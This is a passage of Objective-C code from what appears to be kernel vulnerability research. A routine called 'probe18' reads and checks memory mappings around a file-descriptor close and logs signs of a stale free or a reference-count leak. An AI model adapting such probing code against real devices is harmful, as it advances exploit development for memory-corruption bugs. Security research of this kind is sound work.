        [[ProbeLog shared] log:@"probe18: B late flow ac={r=%ld,e=%d} af={r=%ld,e=%d} late_uaddr=%llu",
            late_ac, late_ace, late_af, late_afe, late_uaddr];
        int new_s = p18_safe_read1(late_uaddr);
        int new_v = p18_mapping_vec(late_uaddr);
        uint64_t new_base = 0, new_size = 0;
        int new_r = p18_region_probe(late_uaddr, &new_base, &new_size);
        int same_region = (old_r == 0 && new_r == 0 && old_base == new_base && old_size == new_size) ? 1 : 0;
        [[ProbeLog shared] log:@"probe18: B late check safe=%d vec=%d region_rc=%d base=%llu size=%llu same_region_as_old=%d",
            new_s, new_v, new_r, new_base, new_size, same_region];

        [[ProbeLog shared] log:@"probe18: B closing fd now pre_flow=%d old_uaddr=%llu old_safe=%d old_vec=%d late_ok=%d late_uaddr=%llu late_vec=%d same_region=%d (D>=1 => close-path free/stale panic; clean D<0 => late_vec bit0=1)",
            pre_ok, probe_uaddr, old_s, old_v, late_ok, late_uaddr, new_v, same_region];
        close(fd);
        int old_s2 = p18_safe_read1(probe_uaddr);
        int old_v2 = p18_mapping_vec(probe_uaddr);
        int old_r2 = p18_region_probe(probe_uaddr, NULL, NULL);
        int new_s2 = p18_safe_read1(late_uaddr);
        int new_v2 = p18_mapping_vec(late_uaddr);
        uint64_t nb2 = 0, ns2 = 0;
        int new_r2 = p18_region_probe(late_uaddr, &nb2, &ns2);
        [[ProbeLog shared] log:@"probe18: B post close old{safe=%d,vec=%d,reg=%d} late{safe=%d,vec=%d,reg=%d,base=%llu,size=%llu} late_mapped=%d (bit0=1 => overcount leak D<0; bit0=0 => D=0 or rotated)",
            old_s2, old_v2, old_r2, new_s2, new_v2, new_r2, nb2, ns2, p18_mapping_present(late_uaddr)];
    }

    [[ProbeLog shared] log:@"probe18: all attempts completed without panic"];
}
